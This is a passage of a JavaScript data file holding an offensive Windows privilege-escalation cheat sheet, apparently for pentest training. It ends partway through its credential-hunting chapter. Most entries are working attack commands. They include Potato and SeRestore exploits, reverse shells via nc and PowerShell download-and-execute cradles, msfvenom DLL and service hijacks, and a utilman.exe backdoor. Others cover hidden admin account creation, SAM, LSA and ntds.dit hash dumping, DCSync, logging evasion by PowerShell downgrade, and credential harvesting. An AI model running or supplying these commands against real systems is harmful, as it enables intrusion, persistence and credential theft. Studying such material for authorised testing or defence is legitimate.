checklist["windows_privesc"] = [
    {
        chapter: "1. Identity & users",
        checks: [
            {
                title: "Current user, privileges & sessions",
                description: "Your privileges and groups, the other users and who is logged on.",
                code: `# 1. Show your username, token privileges and group memberships
# Note: abusable privileges -> chapter 2, privileged groups -> chapter 3
whoami
whoami /priv
whoami /groups

# 2. List local users and the details of your own account
Get-LocalUser # net user
Get-LocalUser $($env:USERNAME)

# 3a. List local groups, or the details of one group
Get-LocalGroup # net localgroup
Get-LocalGroup <GROUPNAME>

# 3b. List the members of a group (e.g. Administrators)
Get-LocalGroupMember <GROUPNAME>  # net localgroup <GROUPNAME>

# 4. Show environment variables - look for credentials and odd PATH entries
cmd /c "set"

# 5. Show logged-on users/sessions - are you alone? is an admin logged on?
qwinsta`,
                code_language: synt_powershell,
            },
        ]
    },
    {
        chapter: "2. Privileges: tokens",
        // https://github.com/gtworek/Priv2Admin
        checks: [
            {
                title: "SeImpersonatePrivilege (Potatoes)",
                description: "Common on service accounts: a Potato exploit gives SYSTEM.",
                code: ``,
                command_list: [
                    {
                        "description": "Check your privileges (whoami /priv)",
                        "command": `# 1. List your privileges - SeImpersonatePrivilege must be listed (Disabled is fine)
whoami /priv

# 2. Look up every listed privilege in Priv2Admin to see how it leads to SYSTEM
# Reference: https://github.com/gtworek/Priv2Admin`
                    },
                    {
                        "description": "GodPotato (Server 2012 - 2022 / Windows 8 - 11)",
                        "command": `# Reference: https://github.com/BeichenDream/GodPotato

# 1. Upload the GodPotato build matching the installed .NET (NET2, NET35 or NET4)
# Download: https://github.com/BeichenDream/GodPotato/releases/tag/V1.20
...

# 2. Test it: the output of whoami should be nt authority\\system
.\\GodPotato-NET4.exe -cmd "cmd /c whoami"

# 3. Create local admin 'tempUserG' and disable remote UAC (for psexec/evil-winrm)
.\\GodPotato-NET4.exe -cmd "cmd /c net user tempUserG DiffPword951 /add";
.\\GodPotato-NET4.exe -cmd "cmd /c net localgroup Administrators tempUserG /add";
.\\GodPotato-NET4.exe -cmd "cmd /c reg add HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System /v LocalAccountTokenFilterPolicy /t REG_DWORD /d 1 /f";`
                    },
                    {
                        "description": "PrintSpoofer (Windows 10 / Server 2016 - 2019)",
                        "command": `# Note: requires the Print Spooler service to be running on the target

# 1. Download PrintSpoofer (64-bit; a 32-bit build exists) and upload it
wget https://github.com/itm4n/PrintSpoofer/releases/download/v1.0/PrintSpoofer64.exe

# 2a. Spawn an interactive SYSTEM PowerShell in your current shell
PrintSpoofer64.exe -i -c powershell.exe

# 2b. Or send a SYSTEM reverse shell via C:\\Temp\\nc.exe (set your own IP/port)
PrintSpoofer64.exe -c "c:\\Temp\\nc.exe 10.10.13.37 1337 -e cmd"`
                    },
                    {
                        "description": "JuicyPotato / SweetPotato (before Server 2019 / Windows 10 1809)",
                        "command": `# Reference: https://jlajara.gitlab.io/Potatoes_Windows_Privesc
# Note: the reference lists which Potato fits which OS; SweetPotato likely works too

# 1. Download JuicyPotato and upload it to the target
# Project: https://github.com/ohpe/juicy-potato
wget https://github.com/ohpe/juicy-potato/releases/download/v0.1/JuicyPotato.exe

# 2. Run a command as SYSTEM - here a reverse shell via Invoke-PowerShellTcp.ps1
# Note: host the script on port 80 and listen on {{LPORT}}
# Note: -c needs a CLSID valid for the target OS: https://ohpe.it/juicy-potato/CLSID/
.\\JuicyPotato.exe -l 1337 -c "{4991d34b-80a1-4291-83b6-3328366b9097}" -p "c:\\windows\\system32\\cmd.exe" -a "/c powershell IEX(New-Object Net.WebClient).DownloadString('http://{{LHOST}}:80/Invoke-PowerShellTcp.ps1');Invoke-PowerShellTcp -Reverse -IPAddress {{LHOST}} -Port {{LPORT}}" -t *`,
                    },
                ],
                code_language: synt_powershell,
            },
            {
                title: "SeBackupPrivilege",
                description: "Read any file: copy the SAM/SYSTEM hives or ntds.dit and dump the hashes.",
                code: ``,
                command_list: [
                    {
                        "description": "Check your privileges (whoami /priv)",
                        "command": `# 1. List your token privileges - SeBackupPrivilege must be listed
# Note: Backup Operators get it only when elevated - see 'UAC Elevation via RDP'
whoami /priv

# 2. Look up every listed privilege in Priv2Admin to see how it leads to SYSTEM
# Reference: https://github.com/gtworek/Priv2Admin

# Reference: https://github.com/nickvourd/Windows-Local-Privilege-Escalation-Cookbook/blob/master/Notes/SeBackupPrivilege.md
# Reference: https://medium.com/r3d-buck3t/windows-privesc-with-sebackupprivilege-65d2cd1eb960`
                    },
                    {
                        "description": "Dump local SAM hashes (SAM + SYSTEM hive)",
                        "command": `# 1. Create a temp directory (target machine)
mkdir C:\\temp

# 2. Save the SAM and SYSTEM registry hives to C:\\windows\\temp (target machine)
# Note: the files in System32\\config are locked - reg save exports the live hives
reg save hklm\\sam C:\\windows\\temp\\sam.hive
reg save hklm\\system C:\\windows\\temp\\system.hive

# 3. Download sam.hive and system.hive (e.g. evil-winrm 'download')

# 4. Dump the local NTLM hashes (attacker machine) - pass-the-hash or crack them
secretsdump.py -sam sam.hive -system system.hive LOCAL`
                    },
                    {
                        "description": "Copy files from protected directories (robocopy /b)",
                        "command": `# Reference: https://github.com/k4sth4/SeBackupPrivilege

# 1. Copy a protected folder (here: Administrator's desktop) - /b ignores the ACL
robocopy /b C:\\users\\administrator\\desktop C:\\Windows\\temp\\test`
                    },
                    {
                        "description": "Dump LSA secrets (SECURITY + SYSTEM hive)",
                        "command": `# Note: LSA secrets = service passwords, cached logons, machine hash

# 1. Save the SAM and SECURITY hives to C:\\windows\\temp (target machine)
reg save hklm\\sam C:\\windows\\temp\\sam.hive
reg save hklm\\security C:\\windows\\temp\\security.hive

# 2. Download the hives and dump the LSA secrets (attacker machine)
# Note: also needs system.hive - save it as shown in 'Dump local SAM hashes'
secretsdump.py -security security.hive -system system.hive LOCAL`
                    },
                    {
                        "description": "Dump AD hashes from ntds.dit on a DC (diskshadow)",
                        "command": `# Note: DCs only - a shadow copy makes ntds.dit readable

# 1. Save the lines below (without the quotes) as script.txt (attacker machine)
"""
set verbose on
set metadata C:\\Windows\\Temp\\meta.cab
set context clientaccessible
set context persistent
begin backup
add volume C: alias cdrive
create
expose %cdrive% E:
end backup
"""

# 2. Convert it to Windows line endings, then upload it to the target
unix2dos script.txt

# 3. Run diskshadow - exposes a shadow copy of C: as drive E: (target)
diskshadow /s script.txt

# 4. Copy ntds.dit and the SYSTEM hive from E: in backup mode (target)
robocopy /b E:\\Windows\\ntds . ntds.dit
robocopy /b E:\\Windows\\System32\\config system SYSTEM

# 5. Download ntds.dit and SYSTEM to your attacker machine
...

# 6. Dump all domain hashes from ntds.dit + SYSTEM (attacker machine)
secretsdump.py -ntds ntds.dit -system SYSTEM LOCAL`
                    },
                ],
                code_language: synt_powershell
            },
            {
                title: "SeRestorePrivilege",
                description: "Write any file: hijack a SYSTEM binary or service.",
                code: ``,
                command_list: [
                    {
                        "description": "Check your privileges (whoami /priv)",
                        "command": `# 1. List your token privileges - SeRestorePrivilege must be listed
whoami /priv

# 2. Look up every listed privilege in Priv2Admin to see how it leads to SYSTEM
# Reference: https://github.com/gtworek/Priv2Admin

# Reference (original tool): https://github.com/xct/SeRestoreAbuse
# Reference (fork): https://github.com/N1et/SeRestoreAbuseWithRevShell
# Reference: https://book.hacktricks.wiki/en/windows-hardening/windows-local-privilege-escalation/privilege-escalation-abusing-tokens.html
# Note: lets you write any file regardless of its ACL - use 'move', not 'copy'`
                    },
                    {
                        "description": "SeRestoreAbuse.exe (reverse shell as SYSTEM)",
                        "command": `# 1. Download the pre-compiled SeRestoreAbuse.exe:
# https://github.com/N1et/SeRestoreAbuseWithRevShell/tree/main/x64/Release
....

# 2. Upload the .exe to the target and start a listener (attacker machine)
rlwrap nc -lvnp {{LPORT}}

# 3. Run it on the target - the shell connects back as SYSTEM
.\\SeRestoreAbuse.exe -revshell {{LHOST}}:{{LPORT}}`
                    },
                    {
                        "description": "Replace utilman.exe with cmd.exe (requires RDP)",
                        "command": `# 1. Rename utilman.exe to utilman.old and cmd.exe to utilman.exe (target machine)
move C:\\Windows\\System32\\utilman.exe C:\\Windows\\System32\\utilman.old
move C:\\Windows\\System32\\cmd.exe C:\\Windows\\System32\\utilman.exe

# 2. Connect to the target with RDP (no need to log in)
rdesktop {{RHOST}}

# 3. On the login screen press 'Windows key + U' - opens cmd.exe as SYSTEM
...
`
                    },
                ],
                code_language: synt_powershell
            },
            {
                title: "SeManageVolumePrivilege",
                description: "Get write access to C:\\ and plant a DLL that a SYSTEM process loads.",
                code: ``,
                command_list: [
                    {
                        "description": "Check your privileges (whoami /priv)",
                        "command": `# 1. List your token privileges - SeManageVolumePrivilege must be listed
whoami /priv

# 2. Look up every listed privilege in Priv2Admin to see how it leads to SYSTEM
# Reference: https://github.com/gtworek/Priv2Admin

# Reference: https://medium.com/@0xrave/nagoya-proving-grounds-practice-walkthrough-active-directory-bef41999b46f
# Reference: https://systemweakness.com/proving-grounds-practise-active-directory-box-access-79b1fe662f4d`
                    },
                    {
                        "description": "Hijack tzres.dll (trigger: systeminfo)",
                        "command": `# 1. Download SeManageVolumeExploit.exe and upload it to the target
wget https://github.com/CsEnox/SeManageVolumeExploit/releases/download/public/SeManageVolumeExploit.exe

# 2. Run it: Users get full control over C:\\ (check with icacls)
SeManageVolumeExploit.exe

# 3. Generate a reverse shell DLL named tzres.dll and upload it to the target
msfvenom -a x64 -p windows/x64/shell_reverse_tcp LHOST={{LHOST}} LPORT={{LPORT}} -f dll -o tzres.dll

# 4. Copy tzres.dll into the 'wbem' directory (target machine)
copy tzres.dll C:\\Windows\\System32\\wbem\\tzres.dll

# 5. Start a listener on your attacker machine
create a listener (e.g. : rlwrap nc -lvnp {{LPORT}})

# 6. Trigger the DLL: systeminfo makes WMI load tzres.dll - the shell connects back
systeminfo`
                    },
                    {
                        "description": "Hijack Printconfig.dll (trigger: COM object)",
                        "command": `# Reference: https://github.com/Daniel-Ayz/OSCP
# Note: first do steps 1-3 of the 'tzres.dll' entry, naming the DLL Printconfig.dll

# 1. Copy Printconfig.dll to the print driver folder (answer Yes to overwrite)
copy Printconfig.dll C:\\Windows\\System32\\spool\\drivers\\x64\\3\\

# 2. Start a listener on your attacker machine
rlwrap nc -lvnp {{LPORT}}

# 3. Trigger the DLL by creating the print COM object (PowerShell, target)
powershell
$type = [Type]::GetTypeFromCLSID("{854A20FB-2D44-457D-992F-EF13785D2B51}")
$object = [Activator]::CreateInstance($type)

# 4. The listener should now receive a shell as NT AUTHORITY\\SYSTEM

# Note: other trigger (WER): https://github.com/sailay1996/WerTrigger/tree/master`
                    },
                ],
                code_language: synt_powershell
            },
            {
                title: "SeLoadDriverPrivilege",
                description: "Load a vulnerable driver; see the references.",
                code: `# Requirements:
# - You must have SeLoadDriverPrivilege (check with whoami /priv)
# - Interactive shell access

# References:
# https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges#seloaddriverprivilege
# https://github.com/JoshMorrison99/SeLoadDriverPrivilege
# https://github.com/mishell-d96/pentest-resources/tree/main/resources/privesc/windows/windows_tokens/SeLoadDriverPrivilege
# https://0xdf.gitlab.io/2020/10/31/htb-fuse.html#priv-svc-print--system

# Exploitation:
# 1. Copy the binary seLoadDriverAbuse.exe to the system
upload seLoadDriverAbuse.exe

# 2. Execute the binary with the --pwn flag
.\\seLoadDriverAbuse --pwn

# 3. Notice the new user that has been added to the administrator group, continue with that
...`,
                code_language: synt_powershell
            },
            {
                title: "Service account: FullPowers",
                description: "Restore the stripped privileges of LOCAL/NETWORK SERVICE (incl. SeImpersonate).",
                code: `# Requirements:
# - A shell as LOCAL SERVICE or NETWORK SERVICE with only a few privileges

# Explanation:
# FullPowers runs a task as the same account, restoring its default privileges
# (incl. SeImpersonatePrivilege) - then continue with 'SeImpersonatePrivilege'
    
# Reference:
- https://github.com/itm4n/FullPowers

# 1. Check the restored privileges (look for SeImpersonatePrivilege)
./FullPowers.exe -c 'whoami /priv'

# 2. Spawn a reverse shell with the restored privileges
# Note: host Invoke-PowerShellTcp.ps1 on port 80 and start a listener first
./FullPowers.exe -c "powershell IEX(New-Object Net.WebClient).DownloadString('http://{{LHOST}}:80/Invoke-PowerShellTcp.ps1');Invoke-PowerShellTcp -Reverse -IPAddress {{LHOST}} -Port {{LPORT}}"`,
                code_language: synt_powershell,
            },
        ]
    },
    {
        chapter: "3. Group memberships",
        checks: [
            {
                title: "Server Operators",
                description: "Reconfigure a SYSTEM service to run your payload.",
                code: `# Requirements:
# - Membership of 'Server Operators' (whoami /groups) - a domain controller group

# Explanation:
# Reference: https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges#server-operators
# Server Operators administer DCs and have these rights:
# Allow log on locally
# Back up files and directories
# Change the system time
# Change the time zone
# Force shutdown from a remote system
# Restore files and directories
# Shut down the system
# Note: they can also reconfigure and restart most services - abused below
    
# References:
- https://www.hackingarticles.in/windows-privilege-escalation-server-operator-group/
- https://adminions.ca/books/windows-attacks-and-enumerations/page/windows-local-privilege-escalation

# 1. Start a listener (attacker machine)
rlwrap nc -lvnp {{LPORT}}

# 2. Generate a reverse shell .exe and upload it (example: evil-winrm 'upload')
msfvenom -p windows/x64/shell_reverse_tcp LHOST={{LHOST}} LPORT={{LPORT}} -f exe > reverse.exe
upload reverse.exe

# 3. Point the binPath of service 'vss' to your uploaded shell (target)
sc.exe config vss binPath="C:\\Path\\reverse.exe"

# 4. Stop the 'vss' service (target machine)
sc.exe stop vss

# 5. Start 'vss' - runs your shell as SYSTEM (a timeout error is normal)
sc.exe start vss`,
                code_language: synt_bash,
            },
            {
                title: "Backup Operators (remote)",
                description: "Save a DC's hives remotely, then DCSync with the machine account hash.",
                code: `# Requirements:
# - Credentials of a 'Backup Operators' member (only tested in an AD environment)
# - Run from your attacker machine (impacket)

# Explanation:
# Backup Operators may remotely save the SAM, SYSTEM and SECURITY hives;
# the machine account hash in them allows a DCSync of ntds.dit
    
# Reference: https://www.thehacker.recipes/ad/movement/credentials/dumping/sam-and-lsa-secrets

# 1. Remotely save the SAM, SYSTEM and SECURITY hives to the SYSVOL share
reg.py '{{DOMAIN}}'.'{{ROOTDNS}}'/'{{USERNAME}}':'{{PASSWORD}}'@{{RHOST}} save -keyName 'HKLM\\SAM' -o '\\\\{{RHOST}}\\SYSVOL\\'
reg.py '{{DOMAIN}}'.'{{ROOTDNS}}'/'{{USERNAME}}':'{{PASSWORD}}'@{{RHOST}} save -keyName 'HKLM\\SYSTEM' -o '\\\\{{RHOST}}\\SYSVOL\\'
reg.py '{{DOMAIN}}'.'{{ROOTDNS}}'/'{{USERNAME}}':'{{PASSWORD}}'@{{RHOST}} save -keyName 'HKLM\\SECURITY' -o '\\\\{{RHOST}}\\SYSVOL\\'

# 2. Download SAM, SYSTEM and SECURITY from SYSVOL (e.g. smbclient)
...

# 3. Dump hashes and LSA secrets - note the machine account hash ($MACHINE.ACC)
secretsdump.py -sam SAM -system SYSTEM -security SECURITY LOCAL

# 4. DCSync all domain hashes with the machine account (or an admin) hash
secretsdump.py -hashes '{{HASH}}' '{{DOMAIN}}'.'{{ROOTDNS}}'/'{{USERNAME}}'\@{{RHOST}}

# Example: DCSync as machine account 'DC01$' (lab domain medtech.com)
secretsdump.py -hashes 'aad3b435b51404eeaad3b435b51404ee:0553a08c0df714d3fa0d681e25640909' 'medtech'.'com'/'DC01\$'@192.168.42.10`,
                code_language: synt_bash,
            },
            {
                title: "UAC elevation via RDP",
                description: "Filtered token? 'Run as administrator' over RDP unlocks your group privileges.",
                code: `# Requirements:
# - Membership of a privileged group (e.g. Backup Operators, Server Operators)
# - You have RDP access to the target machine

# Explanation:
# When a member of a privileged group logs in, UAC creates two tokens:
# - Filtered token (default): dangerous privileges are stripped
# - Full token (locked): all group privileges are present
#
# "Run as administrator" with your OWN credentials unlocks the full token,
# which reveals privileges such as SeBackupPrivilege and SeRestorePrivilege.

# Reference:
- https://book.hacktricks.xyz/windows-hardening/active-directory-methodology/privileged-groups-and-token-privileges

# 1. Connect to the target with RDP (attacker machine)
xfreerdp3 /v:'{{RHOST}}' /u:'{{USERNAME}}' /p:'{{PASSWORD}}'

# 2. Run CMD/PowerShell as administrator with YOUR OWN credentials:
# GUI: right-click CMD > "Run as administrator" > enter the credentials

# 3. Verify the extra privileges in the elevated window
whoami /priv

# 4. Continue with the matching check in chapter 2:
# - SeBackupPrivilege     → Dump SAM/SYSTEM, extract hashes
# - SeRestorePrivilege    → Overwrite system files, DLL hijacking
# - SeLoadDriverPrivilege → Load malicious drivers`,
                code_language: synt_bash,
            },
        ]
    },
    {
        chapter: "4. System & network",
        checks: [
            {
                title: "OS version & hotfixes",
                description: "OS build, architecture and installed hotfixes - decides exploits and tools.",
                code: `# 1. Show full system info (save it: input for Windows-exploit-suggester)
systeminfo

# 2. Show only the OS name, version/build and architecture (x64/x86)
systeminfo | findstr /B /C:"OS Name" /C:"OS Version" /C:"System Type"

# Note: build date? Search "<build number> release date"

# 3. List installed hotfixes (KB numbers) - few/old ones hint at kernel exploits
wmic qfe

# 4. Same, filtered to the most useful columns
wmic qfe get Caption,Description,HotFixID,InstalledOn`,
                code_language: synt_powershell,
            },
            {
                title: "Network & listening processes",
                description: "Interfaces, ARP, routes and listening ports with their process.",
                code: `# 1. Show the IP configuration; /all adds DHCP, DNS, MAC and default gateway
ipconfig
ipconfig /all

# 2. Show the ARP cache - other hosts this machine recently talked to
arp -a

# 3. Show the routing table - extra routes point to internal networks to pivot into
route print

# 4. List all listening ports with their PID, process name and binary path
# Note: services on 127.0.0.1 are local only - port-forward them to your machine
"{0,-8}{1,-25}{2,-25}{3,-15}{4,-8}{5,-20}{6,-30}{7}" -f "Proto","LocalAddress","ForeignAddress","State","PID","ProcessName","Description","Path"; netstat -ano | findstr /i listening | % { $p=$_.Split()[-1]; $proc=Get-Process -Id $p -EA SilentlyContinue; $l=$_ -split '\\s+'; "{0,-8}{1,-25}{2,-25}{3,-15}{4,-8}{5,-20}{6,-30}{7}" -f $l[1],$l[2],$l[3],$l[4],$p,$proc.ProcessName,$proc.Description,$proc.Path }`,
                code_language: synt_powershell,
            },
            {
                title: "Installed software",
                description: "Installed applications and versions - look for outdated, exploitable software.",
                code: `# 1. List installed applications and their respective version
Get-ItemProperty HKLM:\\Software\\Microsoft\\Windows\\CurrentVersion\\Uninstall\\*,HKLM:\\Software\\WOW6432Node\\Microsoft\\Windows\\CurrentVersion\\Uninstall\\*,HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Uninstall\\* | Where-Object {$_.DisplayName} | Select-Object @{N='Software Name';E={$_.DisplayName}},@{N='Version';E={$_.DisplayVersion}},@{N='Binary Path';E={if($_.DisplayIcon -and $_.DisplayIcon -match '^[A-Z]:\\\\.*\\.(exe|dll)'){($_.DisplayIcon -split ',')[0].Trim('"')}elseif($_.InstallLocation){$_.InstallLocation.TrimEnd('\\')}else{'N/A'}}} | Sort-Object 'Software Name' | Format-Table -AutoSize

# 2. Check your Downloads and Documents folders for installers, scripts and notes
dir C:\\Users\\$($env:USERNAME)\\Downloads
dir C:\\Users\\$($env:USERNAME)\\Documents`,
                code_language: synt_powershell,
            },
            {
                title: "Defender, AppLocker & firewall",
                description: "What blocks you: Defender, AppLocker, PowerShell language mode and firewall ports.",
                code: ``,
                code_language: synt_powershell,
                command_list: [
                    {
                        "description": "Defender status, AppLocker rules & PowerShell language mode",
                        "command": `# 1a. Show the Defender status - RealTimeProtectionEnabled True = tools get caught
Get-MpComputerStatus
Get-MpComputerStatus | findstr /i RealTimeProtectionEnabled

# 1b. Alternative: query the Defender service state (works from cmd as well)
sc.exe query windefend

# 2a. Show the effective AppLocker rules (allowed paths/publishers)
Get-AppLockerPolicy -Effective | select -ExpandProperty RuleCollections

# 2b. Test which shells and LOLBAS binaries AppLocker allows you to run
$p=Get-AppLockerPolicy -Effective;$x=$p.ToXml();$e=$p.RuleCollections|?{$_.RuleCollectionType -eq 'Exe'};$u="$env:USERDOMAIN\\$env:USERNAME";$w=$env:SystemRoot;$d="$w\\System32","$w\\SysWOW64","$w","$w\\System32\\WindowsPowerShell\\v1.0","$w\\SysWOW64\\WindowsPowerShell\\v1.0","$w\\Microsoft.NET\\Framework\\v4.0.30319","$w\\Microsoft.NET\\Framework64\\v4.0.30319","$w\\Microsoft.NET\\Framework\\v2.0.50727","$env:LOCALAPPDATA\\Microsoft\\WindowsApps";$n='cmd','powershell','powershell_ise','conhost','wt','explorer','wscript','cscript','mshta','rundll32','regsvr32','wmic','forfiles','pcalua','schtasks','at','runas','winrs','wsl','bash','msbuild','installutil','regasm','regsvcs','csc','vbc','jsc','ieexec','Microsoft.Workflow.Compiler','cmstp','msiexec','hh','control','mmc','taskmgr','ftp','scriptrunner','SyncAppvPublishingServer','msdt','odbcconf','infdefaultinstall','presentationhost','bitsadmin','certutil','sc';$d|%{$r=$_;$n|%{Join-Path $r "$_.exe"}}|?{Test-Path $_}|%{$f=Split-Path $_ -Leaf;$t=($p|Test-AppLockerPolicy -Path $_ -User $u -ErrorAction SilentlyContinue).PolicyDecision;[pscustomobject]@{File=$f;Path=$_;RuleInPolicy=[bool]($x -match [regex]::Escape($f));Mode=$e.EnforcementMode;Decision=if(!$e -or $e.Count -eq 0 -or $e.EnforcementMode -eq 'AuditOnly'){'Allowed (Exe rules not enforced)'}elseif(!$t){'Unknown (test failed)'}else{$t}}}|Sort-Object Decision,File|Format-Table -AutoSize

# 3. Show the PowerShell language mode - ConstrainedLanguage blocks most tooling
$ExecutionContext.SessionState.LanguageMode`
                    },
                    {
                        "description": "PowerShell v2 downgrade (no script block logging)",
                        "command": `# 1. Start PowerShell v2 - no script block logging/AMSI (needs .NET 2.0/3.5)
powershell.exe -version 2

# 2. Verify the downgrade worked - Major should be 2
(Get-Host).Version
`
                    },
                    {
                        "description": "Firewall state & open inbound/outbound ports",
                        "command": `# 1. Show the firewall state and default in/outbound policy per profile
netsh advfirewall show allprofiles

# 2. Calculate open/blocked TCP and UDP ports, inbound and outbound (active profile)
# Note: reverse shell -> open outbound port; bind shell -> open inbound port
$s='ActiveStore';$P=@{};$A=@{};$F=@{};Get-NetFirewallPortFilter -PolicyStore $s -All|%{$P[$_.InstanceID]=$_};Get-NetFirewallAddressFilter -PolicyStore $s -All|%{$A[$_.InstanceID]=$_};Get-NetFirewallApplicationFilter -PolicyStore $s -All|%{$F[$_.InstanceID]=$_};$R=@(Get-NetFirewallRule -PolicyStore $s -Enabled True);$ac=@(Get-NetConnectionProfile -EA 0|%{[string]$_.NetworkCategory -replace 'Authenticated'}|select -Unique);if(!$ac){$ac='Public'};$ap={param($L,$v)foreach($x in $L){if($x -eq 'Any'){$lo=1;$hi=65535}elseif($x -match '^([0-9]+)-([0-9]+)$'){$lo=[int]$matches[1];$hi=[int]$matches[2]}elseif($x -match '^[0-9]+$'){$lo=$hi=[int]$x}else{continue};for($k=$lo;$k -le $hi;$k++){$m[$k]=$v}}};foreach($fp in Get-NetFirewallProfile -PolicyStore $s|?{[string]$_.Name -in $ac}){$n=[string]$fp.Name;$off=[string]$fp.Enabled -eq 'False';foreach($d in 'Inbound','Outbound'){$df=[string]$fp.('Default'+$d+'Action');if($df -eq 'NotConfigured'){$df=if($d -eq 'Inbound'){'Block'}else{'Allow'}};foreach($q in 'TCP','UDP'){$al=@();$bl=@();foreach($r in $R){if([string]$r.Direction -ne $d -or !([string]$r.Profile -eq 'Any' -or [string]$r.Profile -match $n)){continue};$i=$r.InstanceID;$f=$P[$i];if(!$f -or [string]$f.Protocol -notin $q,'Any'){continue};$po=@(if($d -eq 'Inbound'){$f.LocalPort}else{$f.RemotePort});$pg=@($F[$i].Program,$F[$i].Package|?{$_ -and $_ -ne 'Any'}).Count;$ad=@($A[$i].RemoteAddress|?{$_ -and $_ -ne 'Any'}).Count;if([string]$r.Action -eq 'Allow'){if($po -notcontains 'Any' -or !$pg){$al+=$po}}elseif(!$pg -and !$ad){$bl+=$po}};$m=[bool[]]::new(65536);if($off -or $df -eq 'Allow'){. $ap @('Any') $true}else{. $ap @($al|select -Unique) $true};if(!$off){. $ap @($bl|select -Unique) $false};$o=@();$c=@();$st=1;for($k=2;$k -le 65536;$k++){if($k -eq 65536 -or $m[$k] -ne $m[$st]){$t=if($st -eq $k-1){"$st"}else{"$st-$($k-1)"};if($m[$st]){$o+=$t}else{$c+=$t};$st=$k}};'{0} {1} {2}: open {3} | blocked {4}' -f $n,$d,$q,$(if($o){$o -join ', '}else{'none'}),$(if($c){$c -join ', '}else{'none'})}}}`
                    },
                ]
            },
            {
                title: "Disks & SMB shares",
                description: "Extra disks and local shares - often hold backups, scripts or credentials.",
                code: `# 1. List all physical disks
Get-PhysicalDisk

# 2. List all partitions and drive letters - browse any drive other than C:
get-partition

# 3. List the local SMB shares, then show who has access to one share
Get-SmbShare | Select Name, Path, Description
Get-SmbShareAccess -Name <SHARENAME>`,
                code_language: synt_powershell,
            },
        ]
    },
    {
        chapter: "5. Automated enumeration",
        checks: [
            {
                title: "winPEAS",
                description: "Broad automated scan; red/yellow = likely escalation path.",
                code: `# Reference: https://github.com/peass-ng/PEASS-ng/tree/master/winPEAS

# 1a. Run the PowerShell version (execution policy bypassed for this run)
# Download: https://github.com/peass-ng/PEASS-ng/blob/master/winPEAS/winPEASps1/winPEAS.ps1
powershell -ep bypass -c ".\\winPEAS.ps1"

# 1b. Or run the .exe (obfuscated, any architecture) - -h lists the check groups
# Download: https://github.com/peass-ng/PEASS-ng/releases/latest/download/winPEASany_ofs.exe
.\\winPEASany_ofs.exe -h`,
                code_language: synt_powershell,
            },
            {
                title: "PowerUp",
                description: "Common misconfigurations, each with an AbuseFunction to exploit it.",
                code: `# Reference: https://github.com/PowerShellMafia/PowerSploit/tree/master/Privesc

# 1. Start a PowerShell session that bypasses the execution policy
powershell -ep bypass

# 2. Dot-source PowerUp.ps1 to load its functions into the session
. .\\Powerup.ps1

# 3. Run all checks (single checks, e.g. Get-ServiceUnquoted: see reference)
Invoke-AllChecks
`,
                code_language: synt_powershell,
            },
            {
                title: "Windows Exploit Suggester",
                description: "Match systeminfo against the (no longer updated) bulletin database.",
                code: `# Reference (python2): https://github.com/AonCyberLabs/Windows-Exploit-Suggester
# Reference (python3): https://github.com/Pwnistry/Windows-Exploit-Suggester-python3.git

# 1. Download the bulletin database to a dated .xlsx file (attacker machine)
./windows-exploit-suggester.py --update

# 2. Save the target's systeminfo output to a .txt file and match it to the database
# Note: the database is no longer updated - recent builds give few results
./windows-exploit-suggester.py --database GENERATED_FILE.xlsx --systeminfo OUTPUT_WINDOWS_SYSTEMINFO.txt`,
                code_language: synt_powershell,
            },
            {
                title: "Metasploit exploit suggester",
                description: "Test a meterpreter session against local exploits (exploit them in chapter 10).",
                code: `# Note: run in msfconsole; requires a meterpreter session on the target

# 1. Background the session (ctrl + z) and list sessions to get its ID
sessions

# 2. Load the local exploit suggester and set your session ID (replace X)
use post/multi/recon/local_exploit_suggester
set SESSION X

# 3. Run it - try the modules marked "The target appears to be vulnerable"
run`,
                code_language: synt_powershell,
            },
        ]
    },
    {
        chapter: "6. Credential hunting",
        checks: [
            {
                title: "Credential grep & Wi-Fi keys",
                description: "Grep files for passwords, keys and tokens; dump saved Wi-Fi keys.",
                code: `# 1. Recursively grep the current directory for credential patterns (password=, ...)
# Note: cd into a web root/app/profile first (skips binaries, >5MB)
$x='\\\\(\\.git|node_modules|vendor|dist|build|\\.venv|venv|__pycache__|\\.idea)\\\\'; $p='(password|passwd|pwd|passphrase|db_(host|name|user|pass|port)|conn(ection)?(_?string)?|secret[_-]?access[_-]?key|access[_-]?key([_-]?id)?|api[_-]?key|app[_-]?key|secret[_-]?key|encryption[_-]?key|signing[_-]?(secret|key)|client[_-]?secret|private[_-]?key|auth[_-]?token|access[_-]?token|refresh[_-]?token|bearer|secret|token|credentials?|auth|username|login)([^a-z0-9\\s]?\\s*[:=]|[^a-z0-9\\s]\\s*,)|[a-z][a-z0-9+.-]*://[^/\\s]+:[^@\\s]+@'; Get-ChildItem -Recurse -Force -Directory -Filter .git -EA 0 | %{ ".git directory found in \`"$($_.Parent.FullName)\`"" }; Get-ChildItem -Recurse -Force -File -EA 0 | ?{ $_.FullName -notmatch $x -and $_.Name -notmatch '\\.(min\\.js|map|lock|svg|exe|dll|pdb|png|jpe?g|gif|ico|pdf|zip|gz|7z|woff2?|ttf|eot|class|jar|so|dylib|pyc|bin|mp[34])$' -and $_.Length -lt 5MB } | Select-String -Pattern $p -EA 0 | %{ $s="$($_.Path):$($_.LineNumber):$($_.Line.Trim())"; $s.Substring(0,[Math]::Min(200,$s.Length)) }

# 2. Show saved Wi-Fi profiles with clear-text keys (try them as user passwords)
netsh wlan show profiles | Select-String ':\\s*(.+)$' | ForEach-Object { $n=$_.Matches.Groups[1].Value.Trim(); $k=(netsh wlan show profile name="$n" key=clear | Select-String 'Key Content|Sleutelinhoud') -replace '.*:\\s*',''; [PSCustomObject]@{SSID=$n;Key=$k} } | Format-Table -AutoSize
`,
                code_language: synt_powershell,
            },
            {
                title: "Secret files by name & extension",
                description: "Find unattend.xml, web.config, KeePass, key and backup files.",
                code: `# 1. List your roaming AppData - app configs and saved sessions live here
dir C:\\Users\\$($env:USERNAME)\\AppData\\Roaming # alternative: dir $env:APPDATA

# 2. Check known credential files (web.config, unattend.xml, sysprep.xml)
'C:\\inetpub\\wwwroot\\web.config','C:\\Windows\\Panther\\unattend.xml','C:\\Windows\\Panther\\Unattend\\unattend.xml','C:\\Windows\\System32\\sysprep\\sysprep.xml' | ?{Test-Path $_} | %{"[+] $_"}
                
# 3. Find files whose NAME suggests credentials (fast, skips Windows/Program Files)
